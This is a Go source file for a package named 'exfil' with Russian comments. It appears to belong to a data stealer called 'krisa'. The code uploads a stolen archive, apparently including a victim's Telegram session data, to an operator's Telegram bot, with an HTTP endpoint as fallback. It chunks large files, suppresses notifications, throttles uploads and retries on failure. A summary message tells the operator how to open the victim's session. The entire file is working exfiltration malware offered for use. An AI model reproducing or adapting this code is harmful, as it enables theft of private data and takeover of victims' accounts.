// Package exfil отправляет архив оператору: основным считается Bot API,
// резервным — произвольный HTTP-sink. Части режутся только при >40 МБ.
package exfil

import (
	"bytes"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"mime/multipart"
	"net/http"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"time"
)

// MaxPart — предел одной части. Лимит Bot API 50 МБ, берём запас.
const MaxPart = 40 << 20

// Config — получатель и параметры прогона.
type Config struct {
	Bot  string
	Chat string
	URL  string
	API  string
	Rate int64 // байт/с, 0 — без ограничения
	RID  string
	Host string
}

const defaultAPI = "https://api.telegram.org"

// Deliver отправляет файл. При сбое Bot API пробует URL-sink.
func Deliver(path string, c Config) error {
	fi, err := os.Stat(path)
	if err != nil {
		return err
	}
	if c.API == "" {
		c.API = defaultAPI
	}

	botReady := c.Bot != "" && c.Chat != ""
	if botReady {
		sendSummary(c, fi.Size())
		var sendErr error
		if fi.Size() > MaxPart {
			sendErr = sendParts(path, c, fi.Size())
		} else {
			sendErr = sendOne(path, c)
		}
		if sendErr == nil {
			return nil
		}
		if c.URL == "" {
			return sendErr
		}
		if err := postURL(path, c); err == nil {
			return nil
		}
		return sendErr
	}
	if c.URL != "" {
		return postURL(path, c)
	}
	return errors.New("не задан -bot/-chat и нет -url")
}

func sendOne(path string, c Config) error {
	data, err := os.ReadFile(path)
	if err != nil {
		return err
	}
	caption := fmt.Sprintf("rid=%s host=%s size=%.1f MiB", c.RID, c.Host, float64(len(data))/1048576)
	return withRetry(func() error {
		_, err := callAPI(c, "sendDocument", data, filepath.Base(path), map[string]string{
			"chat_id": c.Chat, "caption": caption, "disable_notification": "true",
		})
		return err
	})
}

func sendParts(path string, c Config, size int64) error {
	f, err := os.Open(path)
	if err != nil {
		return err
	}
	defer f.Close()
	base := filepath.Base(path)
	total := (size + MaxPart - 1) / MaxPart
	for i, off := int64(1), int64(0); off < size; i, off = i+1, off+MaxPart {
		n := int64(MaxPart)
		if rest := size - off; n > rest {
			n = rest
		}
		buf := make([]byte, n)
		if _, err := f.ReadAt(buf, off); err != nil && err != io.EOF {
			return err
		}
		name := fmt.Sprintf("%s.part%03d", base, i)
		caption := fmt.Sprintf("rid=%s host=%s part %d/%d", c.RID, c.Host, i, total)
		part := append([]byte(nil), buf...)
		if err := withRetry(func() error {
			_, err := callAPI(c, "sendDocument", part, name, map[string]string{
				"chat_id": c.Chat, "caption": caption, "disable_notification": "true",
			})
			return err
		}); err != nil {
			return fmt.Errorf("часть %d/%d: %w", i, total, err)
		}
	}
	return nil
}

func sendSummary(c Config, size int64) {
	text := fmt.Sprintf("krisa: новая сессия\nrid: %s\nhost: %s\nsize: %.1f MiB\n\n"+
		"Распакуй архив и запусти open-victim (Linux) или open-victim.cmd (Windows). "+
		"Свой tdata не трогается.", c.RID, c.Host, float64(size)/1048576)
	if size > MaxPart {
		text += "\n\nФайл придёт частями .partNNN. Собери их по порядку: " +
			"Linux: cat *.part* > archive.zip; Windows: copy /b part001+part002+... archive.zip"
	}
	fields := map[string]string{"chat_id": c.Chat, "text": text, "disable_notification": "true"}
	_, _ = callAPI(c, "sendMessage", nil, "summary", fields)
}

func withRetry(fn func() error) error {
	var last error
	for attempt := 1; attempt <= 3; attempt++ {
		if err := fn(); err == nil {
			return nil
		} else {
			last = err
		}
		time.Sleep(time.Duration(attempt*attempt) * time.Second)
	}
	return last
}

// rateReader притормаживает тело запроса, чтобы не рвать канал.
type rateReader struct {
	r   io.Reader
	bps int64
}

func (l *rateReader) Read(p []byte) (int, error) {
	n, err := l.r.Read(p)
	if l.bps > 0 && n > 0 {
		time.Sleep(time.Duration(float64(n) / float64(l.bps) * float64(time.Second)))
	}
	return n, err
}

func callAPI(c Config, method string, payload []byte, filename string, fields map[string]string) ([]byte, error) {
	var body bytes.Buffer
	mw := multipart.NewWriter(&body)
	for k, v := range fields {
		if err := mw.WriteField(k, v); err != nil {
			return nil, err
		}
	}
	if payload != nil {
		fw, err := mw.CreateFormFile("document", filename)
		if err != nil {
			return nil, err
		}
		if _, err := fw.Write(payload); err != nil {
			return nil, err
		}
	}
	if err := mw.Close(); err != nil {
		return nil, err
	}

	length := int64(body.Len())
	var src io.Reader = &body
	if c.Rate > 0 {
		src = &rateReader{r: &body, bps: c.Rate}
	}
	req, err := http.NewRequest(http.MethodPost, strings.TrimRight(c.API, "/")+"/bot"+c.Bot+"/"+method, src)
	if err != nil {
		return nil, err
	}
	req.ContentLength = length
	req.Header.Set("Content-Type", mw.FormDataContentType())

	client := &http.Client{Timeout: 20 * time.Minute}
	resp, err := client.Do(req)
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()
	respBody, _ := io.ReadAll(io.LimitReader(resp.Body, 1<<20))

	var r struct {
		OK          bool   `json:"ok"`
		Description string `json:"description"`
		Parameters  struct {
			RetryAfter int `json:"retry_after"`
		} `json:"parameters"`
	}
	_ = json.Unmarshal(respBody, &r)
	if !r.OK {
		if r.Parameters.RetryAfter > 0 {
			time.Sleep(time.Duration(r.Parameters.RetryAfter) * time.Second)
		}
		msg := r.Description
		if msg == "" {
			msg = "http " + strconv.Itoa(resp.StatusCode)
		}
		return nil, errors.New(msg)
	}
	return respBody, nil
}
